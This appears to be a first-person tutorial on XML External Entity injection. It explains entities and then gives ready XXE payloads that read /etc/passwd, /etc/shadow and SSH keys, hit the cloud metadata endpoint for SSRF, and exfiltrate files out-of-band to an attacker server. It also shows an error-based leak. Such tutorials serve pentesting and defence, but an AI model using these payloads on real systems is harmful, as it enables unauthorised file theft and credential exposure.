# XXE (XML External Entity) Injection

## Introduction to XXE Injection Vulnerabilities

XXE happens when an XML parser processes external entity references in user-supplied XML. If the parser is configured to allow external entities, I can use them to read local files, make server-side requests (SSRF), or in some cases achieve RCE.

### Where XML is processed

- SOAP web services
- REST APIs accepting `Content-Type: application/xml`
- File uploads (SVG, DOCX, XLSX, PDF — all contain XML internally)
- RSS/Atom feed processors
- Configuration file imports

---

## What is XML?

XML (Extensible Markup Language) structures data in nested tags:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<user>
    <name>Alice</name>
    <email>alice@example.com</email>
</user>
```

### DOCTYPE and entities

XML supports entities — named references that expand to values:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
    <!ENTITY myname "Alice">
]>
<user>
    <name>&myname;</name>
</user>
```

`&myname;` expands to `Alice`.

### External entities

External entities reference content from outside the document:

```xml
<!ENTITY ext SYSTEM "http://evil.com/file">
<!ENTITY ext SYSTEM "file:///etc/passwd">
```

When the parser processes `&ext;`, it fetches and includes the content of that URL or file. That's the vulnerability.

---

## Exploiting a Basic XXE Injection

### File read via XXE

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
    <data>&xxe;</data>
</root>
```

If the app returns the XML content in the response, `/etc/passwd` contents appear where `&xxe;` was.

### Testing for XXE

```
1. Find a request that sends XML data to the server
   (Check Content-Type: application/xml or look for XML in the body)
2. Add a DOCTYPE and entity definition
3. Reference the entity in the existing XML
4. Check if the entity value appears in the response
```

### Common target files

```
file:///etc/passwd
file:///etc/shadow
file:///etc/hosts
file:///var/www/html/config.php
file:///proc/self/environ
file:///root/.ssh/id_rsa
file:///home/user/.ssh/id_rsa
file:///C:/Windows/win.ini          # Windows
file:///C:/inetpub/wwwroot/web.config
```

### XXE for SSRF

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
    <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>
```

The XML parser makes an HTTP request to the metadata endpoint — SSRF via XXE.

---

## Discovering an SSRF Through a Blind XXE

Blind XXE — the entity value isn't returned in the response. Detected via out-of-band callbacks.

### Out-of-band detection

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
    <!ENTITY xxe SYSTEM "http://xxxxxxxx.burpcollaborator.net/xxe-test">
]>
<root><data>&xxe;</data></root>
```

If a request arrives at Burp Collaborator — blind XXE confirmed.

### Exfiltrating data out-of-band

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://MY_SERVER/?data=%file;'>">
    %eval;
    %exfil;
]>
<root><data>test</data></root>
```

This is a parameter entity chain:
1. `%file` reads `/etc/passwd`
2. `%eval` defines another entity that sends the file contents to my server
3. `%exfil` triggers the HTTP request with the file as a query param

Check my server logs for the incoming request containing the file contents.

### Simpler out-of-band via error messages

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
    %eval;
    %error;
]>
```

The parser tries to open a non-existent file with the content of `/etc/passwd` in the path. The error message includes the path — which contains the file contents.

---


_@kayShahbaaz (kayn0x)_
